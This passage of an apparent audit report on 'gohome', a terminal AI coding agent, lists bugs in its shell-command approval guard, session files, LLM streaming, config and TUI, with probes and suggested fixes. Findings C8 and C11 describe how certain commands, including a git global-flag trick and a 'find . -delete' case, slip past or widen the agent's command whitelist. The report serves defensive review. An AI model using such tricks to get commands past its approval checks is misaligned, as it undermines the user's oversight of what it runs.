#### C8 A pattern is suggested for commands that no rule can allow
- Severity: medium
- Where: guard/suggest.go `Suggest`; guard/compile.go `neverMatches`, `Allows`; guard/interp.go `hasUnsafeForm`
- The comment said: "Commands that Allows never approves (see neverMatches) get no suggestion: the rule would never match"; and in `Allows`: "An unbalanced quote is caught by hasUnsafeForm"
- Problem: `Allows` refuses with `neverMatches || hasUnsafeForm`, but `Suggest` checks only `neverMatches`. For `find . -delete` it suggests `^find \.`, for `git diff --output=x` `^git diff`. **Allow always** saves a rule wider than the command, and the same command still prompts next time.
- Suggested fix: move `hasUnsafeForm` into `neverMatches` and call that one function from both places.
- Confidence: confirmed by probe

#### C9 `edit` can leave mixed line ends in a CRLF file
- Severity: medium
- Where: tools/edit.go `MatchEdit`
- The comment said: "when the plain match fails, both texts get CRLF line ends"
- Problem: the new text is converted only when the old text did not match. A one-line `old_string` always matches as it is, so replacing `a` with `a\nx` in a CRLF file writes `a\nx\r\n`.
- Suggested fix: when the file uses CRLF only, convert the line ends of the new text on a plain match too. Add the case to `TestMatchEdit`.
- Confidence: confirmed by probe

#### C10 On Windows a timeout or cancel kills only PowerShell, not what it started
- Severity: medium
- Where: tools/shell_windows.go `detachFromTerminal`; tools/shell.go `Execute`
- The comment said: "no-op on Windows: there is no /dev/tty for child processes to grab"
- Problem: the Unix version also makes the kill reach the whole process group. The Windows comment explains only the terminal half. There, `exec.CommandContext` kills `powershell.exe` alone, so a build or server it started keeps running after "timed out". The name hides the second job of the function.
- Suggested fix: put the shell in a job object with kill-on-close, or run `taskkill /T /F` in `cmd.Cancel`. Rename the function, for example `isolateProcess`.
- Confidence: likely (read, not run on Windows)

#### C11 A git global flag with a separate value hides the subcommand
- Severity: low
- Where: guard/interp.go `unsafeAt`
- The comment said: "these take a separate argument"
- Problem: the list lacks `--attr-source`, so its value is read as the subcommand and the short-flag check uses the wrong one. `git --attr-source HEAD format-patch -o d` is allowed under `^git`; without the flag it is refused.
- Suggested fix: refuse any flag before the subcommand that is not on a known list, instead of guessing.
- Confidence: confirmed by probe

#### C12 The config folder check fails open and depends on a call order
- Severity: low
- Where: guard/configdir.go `SetConfigDirs`, `isConfigWrite`; guard/check.go `Guard.configDirs`
- The comment said: "set once at startup by SetConfigDirs"
- Problem: a folder is skipped silently when `filepath.Abs` fails, and `isConfigWrite` returns false when `os.Getwd` fails. A guard built without `SetConfigDirs` protects nothing, and the field has no lock although the method is exported.
- Suggested fix: pass the folders to `NewGuard`, return the error, and treat a path that cannot be resolved as a config write.
- Confidence: confirmed (by reading; needs a deleted working folder to trigger)

#### C13 Saving the whitelist is not safe against a crash or a reader
- Severity: low
- Where: guard/persist.go `persistToFile`; guard/load_json.go `loadJSONFile`
- The comment said: the file lock is there "so concurrent processes also stay consistent"
- Problem: true for writers only. `loadJSONFile` takes no lock, and the file is truncated before the JSON is written. A gohome that starts at that moment, or after a crash there, reads an empty or partial file and runs with no rules (it fails closed). A partial file then causes C7. On Windows a reader can also get a lock error.
- Suggested fix: marshal first, then write a temp file and rename it, with the lock on a separate `.lock` file.
- Confidence: confirmed (by reading)

#### C14 A SKILL.md that is not a regular file is skipped without a warning
- Severity: low
- Where: skills/scan.go `scanDir`
- The comment said: `readSkillFile` "refuses a file that is not a regular file"
- Problem: ADR-026 says "Scan skips such a file with a warning". `scanDir` checks this first and just continues, also for a broken symlink, so the user never learns why the skill is missing.
- Suggested fix: use `os.Lstat` to tell "no SKILL.md" from "cannot be used", and warn for the second.
- Confidence: confirmed (by reading)

#### C15 "An existing file keeps its mode" is false for setuid and setgid
- Severity: low
- Where: tools/atomic_write.go `writeFileAtomic`
- The comment said: "Chown before writeAndSync sets the mode: chown can clear the setuid and setgid bits"
- Problem: the mode is `info.Mode().Perm()`, which has no such bits, so they are always lost and the reason for the order does not hold. A setgid file loses the bit after an edit. Dropping setuid is a safe result.
- Suggested fix: accept the loss; the order then does not matter. Or keep the bits on purpose.
- Confidence: confirmed by probe

#### C16 Values kept in step only by a comment
- Severity: low
- Where and what:
  - skills/scan.go `isBidiControl` is a copy of `tools.IsBidiControl` ("which this package cannot import", because tools imports skills). Move it to a small package that both import.
  - tools/question.go: `maxQuestions` and `maxQuestionOptions` are typed again as 4 and 6 in `questionSchema`. Build the schema from the constants.
  - sysprompt `DefaultTools` "must match the subagent tool description". No test compares the two.
  - skills `MaxBodyBytes` "matches the read tool's output limit" (`maxReadOutputBytes`), as a second constant.
  - toolstest `Session.ChangedSinceRead` repeats the rule of `session.Session`.
- Confidence: confirmed

#### C17 Errors that are never returned
- Severity: low
- Where: guard `Compile`, `CompileDenylist`, `LoadWhitelist`, `LoadDenylist`
- The comment said: "never returns a non-nil error (signature kept for forward-compatibility and clarity)"
- Problem: cmd/gohome/app.go handles errors that cannot happen, and the signature hides that problems go to the log (C4).
- Suggested fix: drop the error results and return the warnings.
- Confidence: confirmed

### Knowledge with no ADR
- guard/check.go `check`: a call that the classifier flagged gets no suggested pattern, because the whitelist runs before the classifier and a saved `rm*` would skip it for good. In docs/APPROVALS.md, not in ADR-034.
- guard/compile.go `Allows`, `neverMatches`: why a command with `$'`, `${`, an unbalanced quote or an unquoted `{ [ * ?` never matches a rule: the shell expands these in ways the word scanner cannot see. In docs/APPROVALS.md only.
- guard/interp.go `ValidatePattern`: a rule is judged by its literal prefix, and one that leaves the command word open is refused. This is the main design choice of the whitelist and has no ADR.
- guard/sudo.go `maskQuotes`: a scanner, not a shell parser. Here-documents and comments are not handled, so sudo detection can be wrong there.
- guard/flock_windows.go `lockFile`: every process must lock the same byte 0, and Windows locks are mandatory, so a plain reader can fail during a save.
- tools/atomic_write.go `writeFileAtomic`: a file is written in place, not renamed, when it has hard links, when owner or group cannot be kept, or when the folder or the rename does not allow it. A crash can then leave it partly written. Extended attributes and ACLs are lost on a rename.
- tools/shell_unix.go `detachFromTerminal`: `Setsid` does two jobs: no controlling terminal (sudo and ssh cannot prompt over the TUI) and one process group to kill.
- tools/shell.go `Execute`: after the shell ends, gohome waits 2 seconds for a background process that holds the output, then drops the rest of the output.
- tools/read.go `Execute`: the read stamp is taken before the text is read, so a change during the read is seen as a change (`TestRead_StampTakenBeforeReading`).
- agent `CheckKeys` / tools/input_keys.go: the prompt looks up exact JSON keys, but Go decodes keys without regard to case. Without this check a prompt could show another value than the tool uses.

### Comments kept
- tools/web_fetch.go, `client`: ADR-021. The transport must not use a proxy: the address check runs on the connection gohome dials. No test or name shows this, and proxy support is an obvious thing to add.

## Area D: session, llm (anthropic, openai, common, llmtest), config, clipboard, image, vision, lexers (own files), test/e2e



#### D1 A cut-off last line swallows the next message in the session file
- Severity: high
- Where: `session/writer.go`, `OpenWriter`, `run`; `session/load.go`, `load` (every `return true` after a failed decode)
- The comment said: "One write per line, so a failed write is not followed by a lone newline"; `lastCompactionLine`: "Lines that start like a compaction but do not decode (for example, cut short by a full disk) are skipped"
- Problem: the code expects cut-off lines, but the writer appends straight after one. The next event is joined to the fragment, so both are lost. Probe: a file ending in half an assistant line, then the message "SECOND" and its reply. After a load, "SECOND" was gone and the history held only the first message and the reply to the second. No error, no log line. It needs a partial write (full disk) or a power loss. In the same process the write error shows once ("session not saved"), but the next event is still lost after space is free again.
- The same load rule breaks a file with one bad line in the middle. Probe: with a cut assistant line, its tool result stayed as a result with no call. `repairToolResults` adds missing results but never removes such a one. The model APIs refuse a result with no matching call, so the session could fail on every request.
- Suggested fix: in `OpenWriter`, when the file does not end in a newline, write one first; do the same after a short write in `run`. In `load`, log each line that does not decode, and drop results with no matching call.
- Confidence: confirmed (probes); the API refusal is likely, not tested

#### D2 autoCompactPct written as a percentage silently turns auto-compaction off
- Severity: medium
- Where: `config/config.go`, `validate`; `config/defaults.go`, `WithDefaults`; `config/fields.go`, `checkPct`; used in `agent/compact.go`
- The comment said: `WithDefaults`: "autoCompactPct ...: 0 or less means the default"
- Problem: `/config` refuses a value outside 0 to 1, but a hand-edited file is not checked. `"autoCompactPct": 80` loads with no message, and the trigger becomes 80 times the window, so compaction never starts. `contextWarnPct: 80` is quietly replaced by the default instead. The limits live in the editor fields and only partly in `validate`, so the two drift.
- Suggested fix: check the value in `validate` too. Better: let `validate` run the `Check` of each field that is set, so there is one list of rules.
- Confidence: confirmed (probe for the value, code for the trigger)

#### D3 A reply that is not a stream is sent again, and the cause is hidden
- Severity: medium
- Where: `llm/common/stream.go`, `open` (no content type check), `RetryableStreamError`
- The comment said: `RetryableStreamError`: retry "a stream that ended early"; ADR-010: never re-send a prompt the server may have worked on
- Problem: any 200 response with no SSE events counts as "stream ended early" and is retried. Probe: an HTML login page and a normal JSON completion (a server that ignores `stream: true`) each caused 4 requests, and the user saw only "stream ended early". In the JSON case the server did the full work 4 times. An Anthropic-wire server that leaves out the `event:` lines gives the same result, because the translator looks only at the event name.
- Suggested fix: when the body ends with no SSE frame at all, or the content type is not `text/event-stream`, return an error that is not retried and shows the content type and the start of the body.
- Confidence: confirmed (probe)

#### D4 Odd stream endings count as a normal finished reply
- Severity: medium
- Where: `llm/openai/translate.go`, `frame` (`[DONE]`), `chunkError`; `llm/anthropic/translate.go`, `messageStop`, `messageDelta`
- The comment said: "It counts as complete only if a finish_reason was received; otherwise the stream was cut off"
- Problem: that rule holds only when the body ends without `[DONE]`. Probes:
  1. `[DONE]` with no `finish_reason`: a half tool call was sent on as a finished call (the agent then marks its input as invalid), and a cut text would pass as complete.
  2. An error at the top level of a chunk (`{"object":"error","message":"context too long"}`) is ignored. The run ends as an empty reply with no message (see A2).
  3. An error given as a string (`{"error":"model requires more memory"}`) shows "cannot unmarshal string into Go struct field chunk.error". The real text is lost.
  4. Anthropic wire: a tool call with no `content_block_stop` is dropped at `message_stop`, although the stop reason is `tool_use`. The run ends as if the model were done.
  5. Anthropic wire: a second `message_delta` with only usage clears the stop reason and the output count. Input counts are protected against this, these two are not. The "output token limit" notice is then lost.
- Suggested fix: treat `[DONE]` with no finish reason as `ErrStreamEndedEarly`; accept a string error and a top-level error; fail when `message_stop` comes with an open tool block; keep the last non-empty stop reason and count.
- Confidence: confirmed (probes) for the behaviour; which servers send these is not known

#### D5 `Retry-After: 0` with `maxRetries: -1` sends requests without a pause
- Severity: medium
- Where: `llm/common/retry.go`, `doWithRetry`, `parseRetryAfter`
- The comment said: "waits for the Retry-After delay if the server sent one, otherwise for the policy delay"; "never negative"
- Problem: 0, or a date in the past (a clock difference is enough), means no wait at all. Probe: 9,608 requests in 300 ms. With the default limit the 3 retries are used up at once, so a short overload becomes an error.
- Suggested fix: wait at least the policy delay: `max(retryAfter, policy.Delay(retries))`.
- Confidence: confirmed (probe)

#### D6 Only "max tokens" is explained to the user; other early stops are silent
- Severity: medium
- Where: `llm/common/types.go`, `TokenLimitNotice`; `agent/turn.go`, `Turn`
- The comment said: returns "" "for any other stop reason"
- Problem: on the Anthropic wire "refusal" and "model_context_window_exceeded" (the docs say to treat that reply as cut off), and on the OpenAI wire "content_filter", end the run with no notice. The user sees a short or empty reply that looks finished. The reason goes only into the session file and the turn-end event, and not into the file when the reply is empty (see A2).
- Suggested fix: turn it into a `StopNotice` with a text for each known reason, and a general one for a reason gohome does not know.
- Confidence: confirmed (code); not seen live

#### D7 An error response that stalls hangs the request
- Severity: low
- Where: `llm/common/retry.go`, `doWithRetry`; `llm/common/stream.go`, `open`
- The comment said: "There is no total request timeout ... StreamRequest applies an idle-read watchdog instead"
- Problem: the watchdog starts only after the status check. The body of an error response is read with no limit in time. Probe: a 500 with headers and no body, idle timeout 100 ms, waited until the caller's own deadline. A headless run has no such deadline.
- Suggested fix: start the watchdog before any body is read, or read error bodies with a short limit.
- Confidence: confirmed (probe)

#### D8 The Anthropic client does not accept a base URL that ends in /v1, but the vision check does
- Severity: low
- Where: `llm/anthropic/client.go`, `Stream`; `vision/vision.go`, `candidates`
- The comment said: "The Anthropic client adds /v1 itself, but a base URL may already end in it"
- Problem: with such a URL the client posts to `/v1/v1/messages` (probe). The vision check handles a config that cannot work. A trailing slash is handled only there too: the clients build `/v1//chat/completions`. `docs/CONFIGURATION.md` shows the difference only in examples, and `StatusError` does not name the URL.
- Suggested fix: clean the URL once, where the client is built, and use it in both places. Name the URL in a 404.
- Confidence: confirmed (probe)

#### D9 A failed write to a subagent file is never reported
- Severity: low
- Where: `session/writer.go`, `Close`, `Err`; callers `agent/spawn.go`, `childResult`, `resumeParkedChild`; `agent/state.go`, `applySwap`
- The comment said: `Close` "flushes all queued events and closes the file"
- Problem: `Close` returns only the error of closing the file. A caller must also ask `Err()`. `closeWriter` in `cmd/gohome` does; the subagent code and the session swap ignore both. A child file with missing lines then resumes with a gap.
- Suggested fix: `Close` returns the first write error too. Log it in the callers.
- Confidence: confirmed (code)

#### D10 Startup accepts a model config that cannot work
- Severity: low
- Where: `config/startup.go`, `CheckModel`, `DiagnoseStartup`; `config/config.go`, `validate`
- The comment said: `CheckModel` "runs the startup checks for model config name"
- Problem: probe: `"wire": "opnai"` with an empty `baseURL` and `modelName` passes `DiagnoseStartup`. The wire fails later in `llm.New`, so the repair wizard (ADR-020) is not offered; the other two fail only at the first request.
- Suggested fix: check `wire`, `baseURL` and `modelName` in `ResolveModel`. The rules exist in `ModelFields`.
- Confidence: confirmed (probe and code)

#### D11 An empty settings file is fine for the editor but broken for startup
- Severity: low
- Where: `config/config.go`, `readLayer`; `config/repair.go`, `ReadObject`
- The comment said: "A missing or empty file gives an empty object"
- Problem: two readers of the same file disagree. Probe: `Load` fails with "unexpected end of JSON input", `ReadObject` returns an empty object.
- Suggested fix: one reader for both.
- Confidence: confirmed (probe)

#### D12 An image copy is not synced before the rename, and is then reused for ever
- Severity: low
- Where: `image/image.go`, `SaveByHash`
- The comment said: "through a temp file so a reader never sees half a file. An existing file with that name is reused"
- Problem: there is no `Sync`, unlike `config.WriteObject`. After a power loss the renamed file can be empty. The name exists, so the same image is never written again, and an empty image is sent.
- Suggested fix: sync the temp file, and reuse an existing file only when its size matches.
- Confidence: likely (not reproduced)

#### D13 The size limit for a pasted image applies only on send
- Severity: low
- Where: `clipboard/save.go`, `Save`; `clipboard/read_*.go`; limit in `image/image.go`, `checkFile`
- The comment said: nothing; `Save` takes any size
- Problem: clipboard data over 20 MB is read into memory, saved and inserted as a path. Only on send does the user learn that the file is too large.
- Suggested fix: check the size in `Save` with the same limit.
- Confidence: confirmed (code)

#### D14 The "another process wrote to it" case in Truncate is out of date
- Severity: low
- Where: `session/writer.go`, `Truncate`, `run`; `TestWriterTruncateKeepsOtherWritersLines`; ADR-029
- The comment said: "Two gohome processes can have the same session open"
- Problem: since ADR-031 every process that writes a session file holds its lock, so this should not happen. If it does, the cut is skipped with only a log line, and the message removed from the chat comes back on resume.
- Suggested fix: keep the check as a guard, but return an error through `Err`. Correct the consequence in ADR-029.
- Confidence: confirmed (code and ADR)

#### D15 Clean-up: the same thing defined twice, and long functions
- Severity: low
- Where and what:
  - `merge` and `Decode` in `config` both decode over `Settings{AutoCompact: true}`. `merge` can call `Decode`. `CheckGlobal` and `globalBroken` repeat one check.
  - `RetryModeFixed` and `RetryModeExponential` exist in `config` and in `llm/common`; `config` already imports `common`.
  - The `Default` texts in `fields.go` ("120000", "0.80", "16384") repeat the constants in `defaults.go`. No test compares them.
  - The session event names are written out in `EncodeEvent`, `load`, `listingReader`, `blankReader`, `endedParked` and `compactionPrefix`. The last also needs "type" to be the first field. Constants would do. The end reason "parked" is a bare string in `session`, `agent` and `cmd/gohome`.
  - `load` is about 250 lines with six variables shared by one closure, and needed a rule list of 30 lines. A small replay type with one method per event would hold the rules.
  - `Stream` in the two clients is the same but for path and headers.
  - `clipboard.Content`: "Exactly one field is set" is held only by the comment.
  - One SSE line over 1 MiB fails with "bufio.Scanner: token too long" (probe). The session reader avoids this limit on purpose; the SSE reader does not.
- Confidence: confirmed

### Knowledge with no ADR
- `session/lock_windows.go`, `lockOverlapped`: the lock is one byte far beyond the text, because Windows byte-range locks also block reads. A lock at offset 0 would stop other processes from reading the holder's info.
- `session/writer.go`, `run`: the file is truncated by path, because on Windows a file opened with O_APPEND cannot be truncated through its own handle.
- `session/lock.go`, `releaseAndRemove`: the lock file is removed while still held, so a waiting process finds no session file. Windows cannot remove an open file, so it is tried again after the release.
- `clipboard/read_windows.go`: the open clipboard belongs to the OS thread, so the goroutine stays locked to it from open to close. A DIB is converted after closing, so other apps are not blocked. The odd pointer read in `formatBytes` avoids a `go vet` report.
- `clipboard/dib.go`: many apps write 32-bit images with every alpha byte 0; these count as opaque.
- `llm/anthropic/translate.go`, `messageDelta`: some servers send zero input counts first and the real ones here. The real API repeats them, so they replace and are never added (tested).
- `llm/openai/translate.go`, `frame`: the reply ends at a finish reason plus a usage count from that chunk or later, because some servers never send `[DONE]`. An earlier count may not be final (tested; follow-up 52 mentions it).
- `llm/openai/translate.go`: a call with no id gets a new one, and a new id at a used index starts a new call. `reasoning_content` wins over `reasoning`, so text is not doubled.
- `llm/common/stream.go`, `idleReader`: the timer stops while the consumer is slow, so that is not taken for server silence (tested).
- `llm/anthropic/request.go`, `markLastBlock`: thinking blocks cannot carry `cache_control`.
- `config/config.go`, `ChatTemplateEnableThinking`: off by default, because other endpoints may refuse the unknown field (in docs/CONFIGURATION.md).
- `lexers/race_test.go`: the tokenising tests skip under `-race`, where they take over a minute. CI runs them on Windows.
- `lexers/upstream_test.go`, `firstTokens`: some lexers of chroma never finish, so the test has a limit.
- `test/e2e/websearch_test.go`: `GOHOME_E2E_SEARXNG` must be a local address, never a public endpoint.

### Comments kept
- `llm/common/stream.go`, `RetryableStreamError`: ADR-010, an idle timeout is left out on purpose. The code cannot show what is missing.
- `session/load.go`, `load` (approval line): ADR-031, an allowed call may have run, so it is never offered again.
- `clipboard/dib.go`, `dibToPNG`: ADR-023, Windows repeats the colour masks after a V5 header.

## Area E: gohome/internal/tui (first third)



#### E1 The "80% full" warning replaces the "near limit" warning, and warnings go stale
- Severity: high
- Where: tui/model_agent.go `checkContextWarnings`, tui/model.go `SetActiveModel`, tui/model_slash.go `dropOtherSessions`
- The comment said: "fires one-time context-fullness warnings for sv. It updates sv.warned80/warned95 and m.contextNotice"
- Problem: the two flags are independent. When usage jumps straight past the critical level (one large tool result), only `warned95` is set. The next usage event falls into the `else if` and overwrites "Context near limit" with the milder "Context 80% full". Probe with a 100k window: 97000 tokens shows "near limit", then 98000 shows "80% full". The notice is also not checked again when the model changes: after a switch to a 1M window it still says 80% full. The field names are wrong too, since both levels are settings.
- Suggested fix: remove the flags and the stored text. Work out the notice in `notificationLine` from the main session's `Usage`, `contextWindow` and the two settings.
- Confidence: confirmed (probe)

#### E2 Enter in the view of a completed subagent deletes the user's draft
- Severity: high
- Where: tui/model_submit.go `submitText` (case `sv.Completed`), tui/model.go `renderInputRegion`
- The comment said: "A completed session takes nothing" and, in `handleEnter`, "The editor is cleared only when the text was taken"
- Problem: there is one editor for all views. In a completed child view it is hidden behind "[Session complete]", but keys still go to it. Type a draft in main, go to a finished subagent with Ctrl+Right, press Enter to expand an entry: the draft is cleared and not sent. It can only be found again in the history (Ctrl+P). The next case, a subagent that ended but is not marked `Completed` yet, keeps the text on purpose ("Keep the text so the user can send it"), so the two rules contradict each other. Up/Down and Enter on entries also do not work there while a draft exists, with no visible reason.
- Suggested fix: do not clear the editor in the `Completed` case. Better: when the editor is not shown, treat it as empty for the timeline keys and Enter, and do not send typed text to it.
- Confidence: confirmed (probe)

#### E3 A cancel is ignored when the message it is for has not started yet
- Severity: high
- Where: tui/model.go `cancelRunWith`, tui/model_agent.go `sendInputCmd` and `onRunDone`, with cmd/gohome/loop.go `cancelRun` / `cancelLocked`
- The comment said: "A cancelled run still sends a late RunDone, so the count keeps it from ending the next run" (`mainRuns`) and "cancels the current run, if there is one" (loop)
- Problem: cancel run 1, and send message A while run 1 is still stopping (for example a shell command that takes a moment to die). A waits on the input channel. Cancel again: `inputLoop.cancel` is already nil, so nothing happens, but the chat says "Cancelled." When run 1 ends, A runs anyway, with its tool calls. The same gap exists between RunDone and the loop taking the queued messages. Control mode already has `cancelRunOrNext` / `dropCancel` for this; the TUI uses the plain `cancelRun`.
- Suggested fix: let the cancel belong to the input. For example `inputSend` gets a cancel flag that `cancelRunWith` sets and the loop checks before it starts the run. `cancelRunOrNext` alone is not enough: a cancel that arrives just after a run ended would hit the next message.
- Confidence: confirmed (traced in both files, not run live)

#### E4 The TUI reads the file of an `edit` call inside Update, and can freeze
- Severity: high (rare, but there is no way out except kill)
- Where: tui/model_agent.go `onToolCallDone` -> `buildDiffPreview` (diff.go `editDiff`, `os.ReadFile`); the approval preview reads the same way
- The comment said: `sendInputCmd` and the clipboard read say that Update must never wait. This path has no such note.
- Problem: the path comes from the model and is read before any approval. A named pipe or a device blocks `os.ReadFile` for ever. Probe: `Update` hangs on a fifo, so Ctrl+C is dead as well. A very large file is read whole into memory, and a dead network mount hangs. Follow-up 97 covers only the wrong folder, not this. `ctrl+y` also calls `clipboard.WriteAll` in Update with no time limit, while the clipboard read got a command and a 5 second limit (ADR-023).
- Suggested fix: read only regular files up to a size limit (one shared helper for the chat and the prompt), or build the diff in the agent and send it with `tool_call_done`, which also fixes 97. Move the copy into a `tea.Cmd`.
- Confidence: confirmed (probe for the fifo; the clipboard part is read only)

#### E5 A new theme does not reach entries that are already drawn
- Severity: medium
- Where: tui/band.go `SetTheme`, tui/model.go `cacheValid`, caller tui/settings_editor_slash.go `reloadSettings`
- The comment said: "Call it once at startup, before the first render"
- Problem: the comment is stale. `/config` calls it after every save (ADR-028: applied live), and so does the setup wizard. `cacheValid` does not know about the theme, so inline code in older messages keeps the old colour until the window width changes. Probe: `SetTheme` changes nothing on screen, dropping the cache does. `tlTheme` is a package variable, so nothing links it to the caches.
- Suggested fix: drop `cachedLines` of all entries in `SetTheme`, or put a theme counter in the cache key.
- Confidence: confirmed (probe)

#### E6 /model marks the wrong model as "(current)" after --model
- Severity: medium
- Where: tui/model_slash.go `slashModel`, `setModel`; tui/settings_editor_slash.go `reloadSettings`
- The comment said: in reloadSettings, "This session's model choice stays the default that /model marks"
- Problem: the selector uses `settings.DefaultModel` as "the active model", and `setModel` and `reloadSettings` overwrite the in-memory setting to keep that true. Startup with `--model b` does not, so the list marks the default `a` as current and puts it first. Enter then switches the model. The real value is already in `m.configName`. Probe: active `b`, the list shows "a (current)".
- Suggested fix: pass `m.configName` to `NewModelSelector` and delete both overwrites of `DefaultModel`.
- Confidence: confirmed (probe)

#### E7 The file popup stays open when the text changes in another way, and Enter then cuts the text
- Severity: medium
- Where: tui/model_keys.go `updateFileSearch`, `confirmFileSearch`, `replaceAtQuery`; callers in `handleNormalKey`
- The comment said: "checks the editor for an @-prefix file search query after the text changed"
- Problem: only typing and text paste call it. Ctrl+P/Ctrl+N, clipboard paste, Alt+Enter, the external editor and messages put back into the editor do not. `replaceAtQuery` replaces everything after the last `@`. Probe: with the popup open for `@mod`, Ctrl+P recalls "ask @bob about the parser and the tests", and Enter turns it into "ask @model.go ".
- Suggested fix: call `updateFileSearch` once at the end of the key, paste and editor-result handling when the editor value changed. In `confirmFileSearch`, check that the current query is still `m.fileSearch.query`.
- Confidence: confirmed (probe)

#### E8 The settings editor can push the screen past the window
- Severity: medium
- Where: tui/model.go `Update` (WindowSizeMsg), `render`, `renderInputRegion`, `approvalMaxHeight`
- The comment said: "approvalMaxHeight is the line budget for the settings editor"
- Problem: overlays get their height in three ways: help text on every render, the background menu on every render from the room left, and the settings editor only when it opens or the window is resized. When the session tabs appear while `/config` is open (a subagent starts), the budget is out of date. Probe at 80x24: the frame grows from 22 to 25 lines. The function name is also wrong: approvals do not use it.
- Suggested fix: set the settings editor's height in `renderInputRegion` from `promptHeight`, as for the background menu, and delete `approvalMaxHeight`.
- Confidence: confirmed (probe)

#### E9 "Is a run going" has three answers
- Severity: medium
- Where: tui/model_keys.go `handleCtrlC` (`InFlight`) and `handleNormalKey` (`spinner.Active()`), tui/model_slash.go (`runActive()`), tui/model_submit.go (`InFlight`)
- The comment said: several, for example "InFlight stays true: the agent may still be dispatching tools" and "The main run's RunDone is still coming while mainRuns > 0"
- Problem: `InFlight`, `mainRuns` and the spinner are set by hand in about ten handlers, and comments explain when they differ. After a cancel, while the run is still stopping: `/new` says "cancel the run first" although the user just did, `/cancel` adds a second "Cancelled." line, and Ctrl+C offers to quit. A late text delta sets `InFlight` and the spinner back on.
- Suggested fix: one run state on Model (idle, running, stopping) next to `mainRuns`, set in one start and one end function (`startRun`, `slashCompact`, `startParkedRun` and `onRunDone` repeat the same lines). Keys and the spinner read only that.
- Confidence: confirmed (traced)

#### E10 A message the agent already took is put back into the editor by a cancel
- Severity: low
- Where: tui/model.go `cancelRunWith`, `takePendingSteer`; tui/model_keys.go `pullBackUnsent`
- The comment said: "Messages the model never read go back into the editor, not lost"
- Problem: not true when the agent has taken the message from the channel but not reported it yet (it may be attaching an image). `cancelRunWith` ignores what `drainSteer` returns. The text is then in the chat, in the history and in the editor. `pullBackUnsent` handles exactly this case. Probe: both places hold the text.
- Suggested fix: one function that takes back a session's steer (drain, and only if something came out, return it), used by all three.
- Confidence: confirmed (probe)

#### E11 Pasted and externally edited text is cleaned in different places
- Severity: low
- Where: tui/selectlist.go `HandlePaste`; tui/model_keys.go `handleExternalEditorResult`; editor.go `InsertText`, `SetValue`
- The comment said: "Drop \r so CRLF files do not leave stray carriage returns"
- Problem: `InsertText` turns tabs into spaces, `SetValue` does not. Text from Ctrl+G with tabs keeps them, and a tab counts as width 0, so lines run past the window. `SelectListComponent.HandlePaste` adds the raw paste to the filter: a paste of two lines in `/resume` or `/model` breaks the list over two rows and matches nothing. Probe: both seen in the render output.
- Suggested fix: one clean-up function in the editor used by `SetValue` and `InsertText`. In the filter, sanitize and join on one line (`onOneLine`).
- Confidence: confirmed (probe)

#### E12 Status messages are called transient but never expire
- Severity: low
- Where: tui/model.go `statusMsg`; tui/model_keys.go
- The comment said: "statusMsg is a transient message shown near the status bar"
- Problem: nothing clears it but the next message or some commands. "Press Esc again to cancel" is wrong after 500 ms and is still there after the run ended (probe). Handlers compare the text (`== steerPendingMsg`, `== promptDeafMsg`) to know whether they may clear it.
- Suggested fix: a status with an expiry time, as `mouseHintUntil` has, and a small kind in place of the text comparison.
- Confidence: confirmed (probe)

#### E13 The sub-modes of an approval prompt are three booleans, checked in the same order by hand
- Severity: low
- Where: tui/model_approval.go `handleApprovalKey`, `chooseApprovalOption`; tui/model_keys.go `handlePaste`; approval.go
- The comment said: "Same order as handleApprovalKey" and "option i: 0 Allow once, 1 Allow always, 2 Deny and stop ..."
- Problem: `sudoStage`, `steering` and `editing` exclude each other, but only the order of the checks says so, in two files. Paste also skips the `low` check that keys have, so it fills a field the user cannot see (Enter stays blocked). The option numbers 0 to 4 are literals in `approval_options.go`, `chooseApprovalOption`, `selected < 4` and `'1'..'5'`.
- Suggested fix: one `stage` value (menu, pattern, steer, password) with a method that returns the active text field, and named constants for the options.
- Confidence: confirmed (read)

#### E14 Dead session states in the Model
- Severity: low
- Where: tui/model_agent.go `EventSessionSwapped`, `onSessionEnded`; tui/model_submit.go `submitText`
- The comment said: "The view may have been created above with the child default depth" and "replaced sessions are read-only"
- Problem: ADR-024 says a TUI swap is never queued, so `session_swapped` cannot reach the Model, and the `Depth = 0` repair has nothing to repair. `/new` and `/resume` drop all other views, so the "replaced session" case cannot occur. Only subagents send `session_ended`, so the main session never becomes `Completed`. B7 reports the same queue from the other side. Related: `getOrCreateSession` makes a view for any unknown ID, so a late event for a dropped session would show up as a subagent tab.
- Suggested fix: remove these branches together with B7. Look views up with a plain lookup, and create them only in `New`, `onSessionStarted` and the load code.
- Confidence: likely (every sender in the repo was checked)

#### E15 The key of the render cache is kept by hand
- Severity: low
- Where: tui/model.go `cacheValid`, `keepCache`; tui/model_agent.go `EventUserImages`
- The comment said: "Images change only here after creation, so drop the cached render instead of keying the cache on them"
- Problem: six `cached...` fields are listed in three places, and `Images`, `DiffPreview`, `ToolName` and the theme are left out for reasons that only comments gave. E5 is a bug of this kind. `cachedDiffStatus` holds `Status`.
- Suggested fix: one comparable `cacheKey` struct, built by one function, with a version number that image and theme changes raise.
- Confidence: confirmed (read)

#### E16 Small ones
- Severity: low
- Where and problem:
  - model.go `mouseHintExpiredMsg`: a second click within 3 seconds loses its hint early, because the timer of the first click clears it (probe). The status bar already checks the time, so the handler need not clear anything.
  - approval.go `ApprovalReqMsg`, question.go `QuestionReqMsg`: "The reply channel must be buffered". An unbuffered one freezes Update. A constructor that makes the channel would hold the rule.
  - model_slash.go: `isSlashCommand` and `IsBuiltinCommand` are the same check, and `slashCommands` and the switch in `handleSlashCommand` are two lists. A table of name and function would be one.
  - `handleCtrlC` and the Esc rule use `time.Now()`, all other timing uses `m.now()`, so tests cannot control the double press.
  - The search for the open `subagent` entry of a call exists in `linkChildTo`, `linkedToCall` and `loadSessionViews`.
- Suggested fix: as given for each.
- Confidence: confirmed

### Knowledge with no ADR
- frontend.go, `Frontend`: `sendMu` is taken before `mu`, and is held while `prog.Send` waits for Update. So nothing called from Update may call `Emit`, `RequestApproval` or anything else that takes `sendMu`: it would deadlock the TUI. `Detach` therefore takes only `mu`.
- frontend.go, `Emit`: between the end of the event loop and the cancel of the program's context, an event that is not a delta can wait. After `Run` returns it does not block.
- frontend.go, `flush`: it takes `pending` while it holds `sendMu`. That keeps events in order.
- model_agent.go, `afterAgentEvent`: `renderPending` and `throttleArmed` look like duplicates but are not. A delta for a view that is not shown also sets `renderPending`, with no timer.
- model_agent.go, `onToolResult`: `e` points into the timeline, so it must be read before the appends below it, which can move the slice.
- model_agent.go, `appendStreamText`: an unfinished escape sequence longer than 4096 bytes is dropped, so an OSC string without an end cannot grow without limit.
